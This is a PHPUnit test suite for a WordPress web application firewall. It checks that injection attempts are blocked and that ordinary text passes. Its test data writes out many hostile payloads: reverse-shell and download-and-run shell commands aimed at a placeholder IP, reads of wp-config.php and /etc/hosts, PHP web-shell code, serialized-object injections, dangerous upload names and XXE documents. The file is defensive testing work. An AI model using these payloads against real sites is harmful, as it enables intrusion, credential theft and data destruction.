<?php

declare(strict_types=1);

namespace ShieldX\Tests;

use PHPUnit\Framework\TestCase;
use ShieldX\Security\MinimalWaf;
use ShieldX\Security\WafSettings;

/** Rules against shell commands, PHP code, PHP objects, dangerous uploads and XML, and the ordinary requests that look like them. */
final class WafCodeCoverageTest extends TestCase
{
    private const FORM = 'application/x-www-form-urlencoded';

    /** @var array<int,mixed> */
    private $globals = [];

    protected function setUp(): void
    {
        $this->globals = [$_SERVER, $_POST, $_FILES];
    }

    protected function tearDown(): void
    {
        [$_SERVER, $_POST, $_FILES] = $this->globals;
    }

    /**
     * Reads a request as WordPress and PHP deliver it, and evaluates it in enforce mode. $body is a list of form fields or the raw text.
     *
     * @param array<string,mixed>|string|null $body
     * @param array<string,mixed> $files
     * @return array<string,mixed>
     */
    private function send(string $uri, $body = null, string $type = self::FORM, array $files = [], string $cookie = ''): array
    {
        $raw = is_array($body) ? http_build_query($body) : (string) $body;
        $slash = static function (array $list): array {
            array_walk_recursive($list, static function (&$value): void {
                $value = addslashes((string) $value);
            });

            return $list;
        };
        $server = ['REQUEST_METHOD' => $body === null ? 'GET' : 'POST', 'REQUEST_URI' => $uri, 'QUERY_STRING' => explode('?', $uri, 2)[1] ?? '', 'HTTP_HOST' => 'example.test',
            'REMOTE_ADDR' => '203.0.113.9', 'HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0', 'HTTP_ACCEPT' => 'text/html,*/*'];
        if ($cookie !== '') {
            $server['HTTP_COOKIE'] = $cookie;
        }
        if ($body !== null) {
            $server += ['CONTENT_LENGTH' => (string) strlen($raw), 'CONTENT_TYPE' => $type];
        }
        $_SERVER = $slash($server);
        $_POST = is_array($body) ? $slash($body) : [];
        $_FILES = $files;
        $settings = new WafSettings(['mode' => 'enforce']);
        $waf = new MinimalWaf(null, $settings);
        // Load the classes first: only php://input is replaced. PHP leaves it empty for multipart forms.
        MinimalWaf::requestFromGlobals($settings, false);
        WafCodeRawBodyStream::$body = strpos($type, 'multipart/') === 0 ? '' : $raw;
        stream_wrapper_unregister('php');
        stream_wrapper_register('php', WafCodeRawBodyStream::class);
        try {
            $request = MinimalWaf::requestFromGlobals($settings, $waf->needsRequestBody($server['REQUEST_METHOD'], $_SERVER));
        } finally {
            stream_wrapper_restore('php');
        }

        return $waf->evaluate($request);
    }

    /**
     * One value in the address, an AJAX form, another form, a multipart form and JSON.
     *
     * @return array<string,array<string,mixed>>
     */
    private function everywhere(string $value, string $field = 'host'): array
    {
        return [
            'address' => $this->send('/?' . $field . '=' . rawurlencode($value)),
            'ajax' => $this->send('/wp-admin/admin-ajax.php', ['action' => 'my_tool', $field => $value]),
            'form' => $this->send('/tool/', ['page' => '2', $field => $value]),
            'multipart' => $this->send('/tool/', ['page' => '2', $field => $value], 'multipart/form-data; boundary=x'),
            'json' => $this->send('/wp-json/tool/v1/run', (string) json_encode([$field => $value]), 'application/json'),
        ];
    }

    /** @param array<string,mixed> $result */
    private static function assertBlocked(string $rule, array $result, string $name): void
    {
        self::assertSame('block', $result['action'], $name);
        self::assertContains($rule, $result['blocking_rules'], $name);
        self::assertSame([false, []], [$result['budget_exhausted'], $result['pcre_errors']], $name);
    }

    /** @param array<string,mixed> $result */
    private static function assertAllowed(array $result, string $name): void
    {
        self::assertSame(['log', [], false, []], [$result['action'], $result['rules'], $result['budget_exhausted'], $result['pcre_errors']], $name);
    }

    /** @return array<string,mixed> */
    private static function upload(string $name): array
    {
        return ['async-upload' => ['name' => $name, 'full_path' => $name, 'type' => 'image/jpeg', 'tmp_name' => '/tmp/phpA', 'error' => 0, 'size' => 482]];
    }

    public function testLoginsWithCommandWordsAreAllowed(): void
    {
        foreach (['Cat@123', 'System@123', 'cat!2024', 'ls-vegas-77', 'id.4.you', 'Sh!ny-day', 'Bash#2024', 'curl fan 99', 'cat', 'id', 'pwd', 'whoami'] as $password) {
            self::assertAllowed($this->send('/wp-login.php', ['log' => 'bob', 'pwd' => $password, 'wp-submit' => 'Log In', 'testcookie' => '1']), 'login: ' . $password);
            self::assertAllowed($this->send('/my-account/', ['username' => 'bob', 'password' => $password, 'login' => 'Log in']), 'shop: ' . $password);
            self::assertAllowed($this->send('/my-account/', ['email' => 'bob@example.com', 'password' => $password, 'register' => 'Register']), 'registration: ' . $password);
            self::assertAllowed($this->send('/members/', ['user' => 'bob', 'pass' => $password]), 'custom: ' . $password);
            self::assertAllowed($this->send('/members/', ['user' => 'bob', 'pass' => $password], 'multipart/form-data; boundary=x'), 'multipart: ' . $password);
        }
        foreach ([['cmd' => 'whoami'], ['0' => 'system', '1' => 'id'], ['command' => 'cat x'], ['pass' => 'cat /etc/hosts'], ['pwd' => 'wget http://203.0.113.9/s']] as $fields) {
            self::assertBlocked('SX-WAF-CRS-012', $this->send('/members/', $fields), (string) json_encode($fields));
        }
        // A login never sends its password in the address.
        self::assertBlocked('SX-WAF-CRS-012', $this->send('/?pass=whoami'), 'address');
    }

    public function testMediaLibraryUploadsAreAllowed(): void
    {
        $fields = ['name' => 'photo.jpg', 'action' => 'upload-attachment', '_wpnonce' => 'e1f2a3b4c5', 'post_id' => '12'];
        foreach (['/wp-admin/async-upload.php', '/wp-admin/admin-ajax.php'] as $uri) {
            self::assertAllowed($this->send($uri, $fields, 'multipart/form-data; boundary=x', self::upload('photo.jpg')), $uri);
        }
        foreach (['upload', 'upload-attachmentx', 'shell', 'filemanager'] as $action) {
            self::assertBlocked('SX-WAF-CRS-012', $this->send('/x.php?action=' . $action), $action);
        }
    }

    public function testCommandsAreRecognized(): void
    {
        foreach ([
            // A new line and a single "&" separate commands too.
            "127.0.0.1\nwget http://203.0.113.9/s.txt -O s.php", "127.0.0.1\r\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1", "x\nphp -r 'system(1);'", "127.0.0.1\nid", "127.0.0.1\nls -la", "\ncurl http://203.0.113.9/s",
            '127.0.0.1 & curl http://203.0.113.9/s.txt -o s.php', '127.0.0.1&id', '127.0.0.1&whoami', 'x & cat wp-config.php', '1&sleep 5&', '1&nslookup -q=cname a.example.org.&',
            // Other commands.
            '1;ls', '1; ls -la', '1&&ls', '1;sleep 11;', '1|sleep 5', '1|ping -c 21 127.0.0.1||x', '1;nslookup a.example.org', '1;nslookup${IFS}a.example.org;#', '1|nslookup a.example.org|x', '1; busybox nc 203.0.113.9 4444 -e sh',
            '1; ncat 203.0.113.9 4444 -e /bin/sh', '1; socat exec:sh tcp:203.0.113.9:4444', '1; rm -rf wp-content', '1; printf "\74?php" > s.php', '1; echo aGk= | base64 -d > s.php', '1; echo test > /tmp/x', '1|echo a1b2c3 x9y8z7||a',
            '1; touch /tmp/pwn', '1; mkfifo /tmp/f', '1; head -c 100 wp-config.php', '1; tac /etc/hosts', '1; base64 wp-config.php', '1; find / -name x', '1; openssl s_client -connect 203.0.113.9:443', '1; cp /etc/hosts x', '1; cp a.txt s.php', '1; env',
            "1| awk 'BEGIN{s=1}'", '1; tar cf - .', '1; kill -9 1', '1; ps aux', '1; fetch http://203.0.113.9/s',
            // The same command by its path, after another word, or with signs that a shell removes.
            '1; /bin/cat /etc/hosts', '1; /usr/bin/id', "1;/bin/bash -c 'x'", '1; /???/c?t /etc/hosts', '1; nohup curl http://203.0.113.9/s', '1; sudo id', '1; env curl http://203.0.113.9/s', '1; c"a"t /etc/hosts', "1; c'a't /etc/hosts",
            '1; c\at /etc/hosts', '1; \wget http://203.0.113.9/s', '1; w$@get http://203.0.113.9/s', '1; (curl http://203.0.113.9/s)', '1; {cat,/etc/hosts}',
            // Windows.
            '127.0.0.1 | dir', '1 & dir C:\\', '1 && cmd /c ver', '1 | cmd.exe /c whoami', '1 | powershell -nop -w hidden -enc SQBFAFgA', '1 | certutil -urlcache -f http://203.0.113.9/s s.php', '1 & bitsadmin /transfer j', '1 | mshta http://203.0.113.9/x.hta',
            '1&ping -n 21 127.0.0.1&', '1|timeout /T 5', '1 | type wp-config.php', '1 | net user', '1 & net user a b /add', '1; CURL http://203.0.113.9/s',
            // A sign behind the command that cuts off the rest of the line, and shorter arguments.
            '127.0.0.1;sleep 5 #', '127.0.0.1&sleep 10 # ', '127.0.0.1);sleep 5)', "127.0.0.1';sleep 5'", '127.0.0.1;sleep 0.5', '127.0.0.1;ls /', '1;ls ~', '1;ls .', '1;ls *', '1;ls #', '127.0.0.1&id #', "127.0.0.1\nid #",
            // The end of "&amp;" without its start is not an HTML code.
            '127.0.0.1;amp;id', ';amp;cat a', 'x;amp;python a', ';amp;amp;id', '1&amp;id', '1&gt;id #',
        ] as $value) {
            foreach ($this->everywhere($value) as $form => $result) {
                self::assertBlocked('SX-WAF-CRS-004', $result, $form . ': ' . $value);
            }
        }
        foreach (['cmd=whoami', 'cmd=ls%20-la', 'system=id', 'exec=/usr/bin/id', 'cmd=mytool%20-x', 'cmd=a%7Cb', 'exec=cat%20x', 'cmd=ifconfig', 'cmd=sudo%20id', 'exec=sudo%20-l', 'cmd=expr%20268409241%20-%202', 'cmd=cp%20a%20b',
            'cmd=getent%20passwd', 'cmd=printenv', 'cmd=ip%20addr', 'cmd=wp%20user%20create%20a%20a@b.c', 'cmd=c%5Cat%20a', 'cmd=c%22%22at%20a'] as $query) {
            self::assertBlocked('SX-WAF-CRS-004', $this->send('/?' . $query), $query);
        }
        self::assertBlocked('SX-WAF-CRS-004', $this->send('/wp-json/tool/v1/run', '{"hosts":["a","127.0.0.1\nwget http://203.0.113.9/s"]}', 'application/json'), 'JSON list');
        self::assertBlocked('SX-WAF-CRS-017', $this->send('/wp-json/tool/v1/run', '{"code":["system(\'id\');"]}', 'application/json'), 'code in a JSON list');
    }

    /** A shell reads "1&amp;sh<file" as three commands, and the second one does nothing. */
    public function testAnEntityBeforeACommandDoesNotHideIt(): void
    {
        foreach (['1&amp;sh</dev/tcp/203.0.113.9/99', '1&amp;cat<wp-config.php', '1&lt;cat<a', '1&nbsp;bash < a', '1&amp;chmod 777 a', '1&amp;chmod +x a', '1&amp;chown www-data:www-data a', '1&amp;wget a.b/c', '1&amp;nc evil 99'] as $value) {
            foreach ($this->everywhere($value) as $form => $result) {
                self::assertContains('SX-WAF-CRS-004', $result['blocking_rules'], $form . ': ' . $value);
            }
        }
        foreach (['HTML &amp; PHP', '/shop/?page=2&amp;id=7&amp;cat=5', 'html&amp;php<br>basics', '<b>dog&amp;cat</b> food', 'dog&amp;cat<a href="/pets">more</a>', 'perl&amp;python tips', 'dog&amp;cat food', 'bash&nbsp;sh and/or zsh'] as $value) {
            foreach ($this->everywhere($value, 'note') as $form => $result) {
                self::assertAllowed($result, $form . ': ' . $value);
            }
        }
    }

    public function testCommandFieldsWithSeveralWordsAreRecognized(): void
    {
        foreach (['cmd=grep x wp-config.php', 'cmd=useradd a', 'exec=userdel a', 'system=grep x a', 'system=wp user list', 'system=wp eval a', 'system=wp eval-file a.php', 'system=wp user create a a@b.example --role=administrator', 'system=mysqldump db', 'system=sudo id', 'system=git clone a', 'system=cp a b', 'system=kill 1', 'system=printenv'] as $body) {
            self::assertBlocked('SX-WAF-CRS-004', $this->send('/tool/', $body), $body);
        }
        foreach (['system=wp', 'system=wp theme', 'system=git hosting', 'system=touch screen', 'system=kill switch', 'system=command centre', 'system=ip camera', 'system=date night', 'system=mount kit', 'system=Windows 11', 'cmd=view'] as $body) {
            self::assertAllowed($this->send('/tool/', $body), $body);
        }
    }

    /** The question mark of "<?php" ends the path, so neither the path nor the query holds the code. */
    public function testPhpCodeInTheRawAddressIsRecognized(): void
    {
        foreach (['/<?php system($_GET[0]); ?>', '/<?=system($_GET[0])?>', '/%3C?php%20system($_GET[0]);%20?%3E', '/a<?php/**/phpinfo();'] as $uri) {
            self::assertBlocked('SX-WAF-CRS-017', $this->send($uri), $uri);
        }
        foreach (['/a%3C?php=8', '/shop/?php', '/list-%3C?=5', '/%3C?phpversion=8&x=(1)'] as $uri) {
            self::assertAllowed($this->send($uri), $uri);
        }
    }

    public function testPhpCodeWithoutAnOpenTagIsRecognized(): void
    {
        foreach ([
            "system('id');", 'phpinfo();', "passthru('id');", "echo shell_exec('id');", 'eval($_POST[1]);', 'assert($_POST[1]);', "assert(base64_decode('x'));", "eval(\\base64_decode('x'));", "eval(hex2bin('73'));", "eval(strrev(';)(ofnipph'));",
            "call_user_func('system','id');", "array_map('system',['id']);", '$_GET[0]($_GET[1]);', "('sys'.'tem')('id');", "throw new Exception(system('id'));", "copy('http://203.0.113.9/s.txt','s.php');", 'wp_set_auth_cookie(1);',
            'die(md5(31337));', 'print(md5(31337));', "';system('id');//", '}phpinfo();//', "file_put_contents('s.php',\$_POST[1]);", "system('id')", '<? system($_GET[0]); ?>', "<?\nsystem(\$_GET[0]);",
            "ob_start();echo file_get_contents(ABSPATH.'x');",
        ] as $value) {
            foreach ($this->everywhere($value, 'code') as $form => $result) {
                self::assertBlocked('SX-WAF-CRS-017', $result, $form . ': ' . $value);
            }
        }
        $bricks = '{"postId":"1","element":{"name":"container","settings":{"query":{"useQueryEditor":true,"queryEditor":"throw new Exception(system(\'id\'));"}}}}';
        self::assertBlocked('SX-WAF-CRS-017', $this->send('/wp-json/bricks/v1/render_element', $bricks, 'application/json'), 'Bricks');
        foreach (['callback' => '\system', 'cb' => 'system', 'function' => 'phpinfo', 'func' => 'assert', 'filter' => 'passthru'] as $field => $value) {
            foreach ($this->everywhere($value, $field) as $form => $result) {
                self::assertBlocked('SX-WAF-CRS-004', $result, $form . ': ' . $field . '=' . $value);
            }
        }
    }

    public function testPhpObjectsAreRecognizedInEveryForm(): void
    {
        foreach (['O:8:"stdClass":+0:{}', 'a:1:{i:0;O:8:"stdClass":0:{}}', 'a:2:{s:3:"a b";i:1;i:0;O:8:"stdClass":0:{}}', 'a:2:{s:200:"' . str_repeat('p', 200) . '";i:1;i:0;O:8:"stdClass":+0:{}}', 'C:11:"ArrayObject":+37:{x:i:0;a:0:{};m:a:0:{}}'] as $value) {
            foreach ($this->everywhere($value) as $form => $result) {
                self::assertBlocked('SX-WAF-CRS-014', $result, $form . ': ' . $value);
            }
            self::assertBlocked('SX-WAF-CRS-018', $this->send('/', null, '', [], 'prefs=' . rawurlencode($value)), 'cookie: ' . $value);
        }
        $array = 'a:2:{s:5:"color";s:3:"red";s:4:"size";s:1:"M";}';
        foreach ($this->everywhere($array) as $form => $result) {
            self::assertAllowed($result, $form . ': ' . $array);
        }
        self::assertAllowed($this->send('/', null, '', [], 'prefs=' . rawurlencode($array)), 'cookie: ' . $array);
    }

    public function testDangerousUploadsAreRecognized(): void
    {
        foreach (['.user.ini', '.htpasswd', 'web.config', 'shell.pht', 'shell.phtm', 'shell.phps', 'shell.php', 'a b=c shell.phtml', '.htaccess'] as $name) {
            self::assertBlocked('SX-WAF-CRS-011', $this->send('/wp-admin/admin-ajax.php', ['action' => 'my_upload'], 'multipart/form-data; boundary=x', self::upload($name)), $name);
        }
        foreach (['photo.jpg', 'my.user.initial.pdf', 'web.config.example.txt', 'photo.phtest.jpg', 'Phtm.png', 'php guide.pdf'] as $name) {
            self::assertAllowed($this->send('/wp-admin/admin-ajax.php', ['action' => 'my_upload'], 'multipart/form-data; boundary=x', self::upload($name)), $name);
        }
        self::assertBlocked('SX-WAF-CRS-011', $this->send('/wp-json/x/v1/upload', '{"filename": "shell.php","data":"aGVsbG8="}', 'application/json'), 'JSON');
        foreach (['.htaccess', '.user.ini', 'uploads/a.php', 'a b.php'] as $name) {
            self::assertBlocked('SX-WAF-CRS-011', $this->send('/wp-json/x/v1/upload', (string) json_encode(['filename' => $name]), 'application/json'), 'JSON: ' . $name);
        }
        self::assertBlocked('SX-WAF-CRS-011', $this->send('/save/', ['file' => ['name' => '.user.ini']]), 'field with a key: .user.ini');
        self::assertBlocked('SX-WAF-CRS-011', $this->send('/wp-json/x/v1/upload', '{"filename":"shell.php","line":1,"data":"aGVsbG8="}', 'application/json'), 'JSON with a line and data');
        self::assertAllowed($this->send('/wp-json/x/v1/errors', '{"frames":[{"filename":"index.php","lineno":12}]}', 'application/json'), 'error report');
        foreach (['filename', 'fileName', 'name'] as $key) {
            $block = '<!-- wp:code {"className":"dark","' . $key . '":"functions.php","language":"php"} --><pre class="wp-block-code"><code>Hello</code></pre><!-- /wp:code -->';
            self::assertAllowed($this->send('/wp-json/wp/v2/posts/12', (string) json_encode(['id' => 12, 'content' => $block]), 'application/json'), 'code block: ' . $key);
            self::assertAllowed($this->send('/wp-admin/post.php', ['action' => 'editpost', 'content' => $block]), 'code block, classic: ' . $key);
        }
        foreach (['a=b.php', 'a&b c.php', 'x/.htaccess', '.user.ini'] as $name) {
            self::assertBlocked('SX-WAF-CRS-011', $this->send('/save/', ['filename' => $name]), 'field: ' . $name);
        }
        self::assertBlocked('SX-WAF-CRS-011', $this->send('/save/', ['file' => ['name' => 'shell.php']]), 'field with a key');
        self::assertAllowed($this->send('/wp-json/x/v1/upload', '{"name":"Notes on index.php","filename":"report.final.pdf"}', 'application/json'), 'JSON text');
        foreach (['auto_prepend_file=a.jpg', 'php_value auto_prepend_file /tmp/a.jpg', 'AddHandler application/x-httpd-php .jpg', "<FilesMatch \"\\.jpg$\">\nSetHandler application/x-httpd-php\n</FilesMatch>"] as $value) {
            foreach ($this->everywhere($value, 'content') as $form => $result) {
                self::assertBlocked('SX-WAF-CRS-011', $result, $form . ': ' . $value);
            }
        }
        // A contact form: the name field stands before a message that mentions a file.
        foreach ([self::FORM, 'multipart/form-data; boundary=x'] as $type) {
            self::assertAllowed($this->send('/contact/', ['your-name' => 'Ann', 'your-message' => "I changed functions.php\nand web.config is missing"], $type), $type);
            self::assertAllowed($this->send('/contact/', ['name' => 'Ann', 'website' => 'https://example.com/index.php', 'message' => 'Hello'], $type), 'website: ' . $type);
        }
    }

    public function testASpaceAndAnEqualsSignDoNotHideAFileName(): void
    {
        foreach (['filename=a b=c.php&data=1', 'filename=a%20b%3Dc.php', 'name=a b=.htaccess', 'x=1&file-name=a b=c=d.phtml', 'name=a b=web.config&z=1'] as $body) {
            foreach (['/wp-admin/admin-ajax.php?action=x', '/wp-json/x/v1/save'] as $uri) {
                parse_str($body, $fields);
                self::assertBlocked('SX-WAF-CRS-011', $this->send($uri, $fields), $uri . ' ' . $body);
                self::assertBlocked('SX-WAF-CRS-011', $this->send($uri, $body), 'raw ' . $uri . ' ' . $body);
            }
        }
        foreach (['name=Ann&message=see index.php', 'name=Ann Lee&redirect=/index.php', 'name=Ann Lee&message=x = 5 in index.php', 'name=a=b&message=web.config'] as $body) {
            parse_str($body, $fields);
            self::assertAllowed($this->send('/contact/', $fields), $body);
            self::assertAllowed($this->send('/contact/', $body), 'raw ' . $body);
        }
    }

    public function testXmlThatLoadsAnExternalFileIsRecognized(): void
    {
        $xml = '<?xml version="1.0"?>';
        foreach ([
            $xml . '<!DOCTYPE r [<!ENTITY x SYSTEM "/etc/hostname">]><r>&x;</r>', $xml . "\n<!-- a -->\n<!DOCTYPE r [\n<!ENTITY % d SYSTEM \"http://203.0.113.9/x.dtd\">%d;]><r/>", $xml . '<!DOCTYPE r SYSTEM "http://203.0.113.9/x.dtd"><r/>',
            '<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="/etc/hostname"/></r>', '<xsl:value-of select="php:function(\'system\',\'id\')"/>',
        ] as $value) {
            self::assertBlocked('SX-WAF-CRS-010', $this->send('/import/', $value, 'text/xml'), $value);
            self::assertBlocked('SX-WAF-CRS-010', $this->send('/import/', (string) json_encode(['xml' => $value]), 'application/json'), 'JSON: ' . $value);
        }
        foreach ([
            $xml . '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd" [ <!ENTITY ns_svg "http://www.w3.org/2000/svg"> ]><svg xmlns="&ns_svg;"></svg>',
            $xml . '<!DOCTYPE cXML SYSTEM "http://xml.cxml.org/schemas/cXML/1.2.014/cXML.dtd"><cXML payloadID="1"></cXML>',
            $xml . '<!DOCTYPE ONIXMessage SYSTEM "http://www.editeur.org/onix/2.1/reference/onix-international.dtd"><ONIXMessage/>',
            $xml . '<rss version="2.0"><channel><title>Tom &amp; Jerry</title></channel></rss>',
        ] as $value) {
            self::assertAllowed($this->send('/import/', $value, 'text/xml'), $value);
        }
        self::assertAllowed($this->send('/wp-comments-post.php', ['comment' => 'To load a file, XML uses <!DOCTYPE r [<!ENTITY x SYSTEM "a.txt">]> at the top.', 'author' => 'Ann']), 'comment');
    }

    public function testOrdinaryTextIsAllowed(): void
    {
        foreach ([
            'HTML, CSS &amp; PHP', 'Python &amp; Perl', 'Open /shop/?page=2&amp;id=7 please', 'HTML, CSS & PHP', 'HTML; CSS; PHP', 'Languages: PHP | Python | Ruby', "Skills:\nPHP\nPython\nPerl\nRuby on Rails", 'python & perl course', 'salt&pepper',
            "Hello team,\nfind attached our brief.\nHead of Marketing will join.\nMore details below:\n- echo show tickets\n- sleep study results\nPing me if anything is missing.\nID 4455", 'Eat well; sleep 8 hours a day', "Eat\nsleep\nrepeat", 'Head & shoulders; more & more',
            "I ran:\ncurl -I https://example.com\nand got 500", 'Please check it with node; node -v', 'How do I use system(\'ls\')? It is off.', 'phpinfo() shows PHP 8.1 on my host', "system('ls') shows nothing here", "\$out = system('ls');\necho \$out;",
            "Add this: <code>\$a = 1; echo '<p>hi</p>'; echo \$a;</code>", 'my system = Windows 11', 'We include("VAT") and die("hard") is a film', 'Meet at 10/12/2026; host: Anna/Bob', 'Use {cat,dog} & {cat,dog}', "Halo kak,\nid pesanan 5521\nkapan dikirim?",
            'Danke; dir auch!', "C'est l'été; d'accord & l'hôtel", '你好；我想要 PHP & Python 课程', 'سلام؛ دوره PHP & Python دارید؟', '¿Tienen talla 5 & 6?', 'see /usr/bin; /usr/local/bin',
            // A link, a number or a dash after "& word".
            'My dog & cat https://youtu.be/dQw4w9WgXcQ', 'Learn PHP & Python https://example.com/course', 'learn html & php https://example.com', 'Black Friday: dog & cat -30% on everything!', 'HTML, CSS & PHP -5 Jahre Erfahrung', 'Please send name & id -see below',
            'Mohon kirim nama & id -nya', 'PHP & Python -Kurs in Berlin', 'I love my dog & cat --they sleep all day', 'Name & ID -4455', 'Dog & cat /pet/food', 'PHP & Python /dev team', 'Golf & tee /home course', "dog\ncat https://example.com/cat.jpg",
            // A short greeting before a line about a command.
            "Hello\n\ncurl -I https://example.com gives 200 but the plugin says 500.\nThanks, Ann", "Hi\nwget https://example.com/a.zip fails on my host", "Hello\n\nphp -v says 8.1, but the site shows 7.4", "Hallo\nping 8.8.8.8 geht, die Seite nicht", "Question\nnode -v prints 18, is that ok?",
            // Everyday words that are also commands.
            'Drink water, walk & sleep 8h', 'Drink water, walk &amp; sleep 8h', 'My routine: gym; sleep 8; repeat', 'Our gross & net user growth is up 4% this quarter.', 'press shift & cmd -5 or ctrl & cmd -Q to lock', 'Press Win+R & cmd /k opens the prompt',
            'I tried tracert & ping 8.8.8.8 and both work', 'Can you check DNS & ping example.com from your side?', 'Check it & ping me.Thanks', 'Please confirm date & time id number', 'Changed files: header.php, footer.php; more info.txt inside the zip',
            '| Variable | env | Default |', '| env | value |', 'dev | env | prod', 'staging; env; prod', 'Passport &amp; id', '<p>Your name &amp; id</p>', 'Room 5 &amp; id #7', '睡觉 & sleep 8', 'an echo; echo dot | tee time',
            // Questions about PHP.
            "In my template I use \$_GET['page'] (sometimes \$_POST) and it returns null.", "What is the difference between \$_POST['a'] ('raw') and filter_input()?", '$_POST["email"] (string) is empty, why?', "phpinfo()\nshows 8.1",
        ] as $text) {
            foreach ($this->everywhere($text, 'comment') as $form => $result) {
                self::assertAllowed($result, $form . ': ' . $text);
            }
        }
        foreach (['exec=1', 'cmd=view', 'cmd=_notify-validate', 'system=metric', 'filter=system', 'callback=jQuery123_456', 'cat=5&id=7&php=8&sh=1', "s=system('ls')", 's=phpinfo()', 'q=phpinfo()', "search=usort(\$a,%20\$b)&per_page=20", 'utm_campaign=dog+%26+cat+-20%25', 'fields=id|name|env'] as $query) {
            self::assertAllowed($this->send('/?' . $query), $query);
        }
        foreach (['phpinfo()', 'usort($a, $b)'] as $title) {
            self::assertAllowed($this->send('/wp-json/wp/v2/posts/12', (string) json_encode(['id' => 12, 'title' => $title]), 'application/json'), 'title: ' . $title);
            self::assertAllowed($this->send('/wp-admin/post.php', ['action' => 'editpost', 'post_title' => $title, 'content' => 'Hello']), 'post_title: ' . $title);
        }
    }

    public function testLongTextsDoNotReachTheMatchLimit(): void
    {
        $jit = (string) ini_get('pcre.jit');
        try {
            foreach (['0', '1'] as $setting) {
                ini_set('pcre.jit', $setting);
                foreach (['name=' . str_repeat('ordinary words ', 2000), 'name=' . str_repeat('a', 30000), 'x=' . str_repeat('one; two | three ', 1800), str_repeat("a=b\n", 7000)] as $body) {
                    $result = (new MinimalWaf(null, new WafSettings(['mode' => 'enforce'])))->evaluate(['method' => 'POST', 'uri' => '/x', 'user_agent' => 'Mozilla/5.0', 'content_type' => 'text/plain', 'body' => $body]);
                    self::assertSame([], $result['pcre_errors'], 'JIT ' . $setting . ': ' . substr($body, 0, 30));
                }
            }
        } finally {
            ini_set('pcre.jit', $jit);
        }
    }
}

/** Stands in for php://input. */
final class WafCodeRawBodyStream
{
    /** @var string */
    public static $body = '';

    /** @var resource|null */
    public $context;

    /** @var int */
    private $position = 0;

    public function stream_open(string $path, string $mode, int $options, ?string &$openedPath): bool
    {
        return true;
    }

    public function stream_read(int $count): string
    {
        $part = (string) substr(self::$body, $this->position, $count);
        $this->position += strlen($part);

        return $part;
    }

    public function stream_eof(): bool
    {
        return $this->position >= strlen(self::$body);
    }

    /** @return array<string,int> */
    public function stream_stat(): array
    {
        return ['size' => strlen(self::$body)];
    }
}
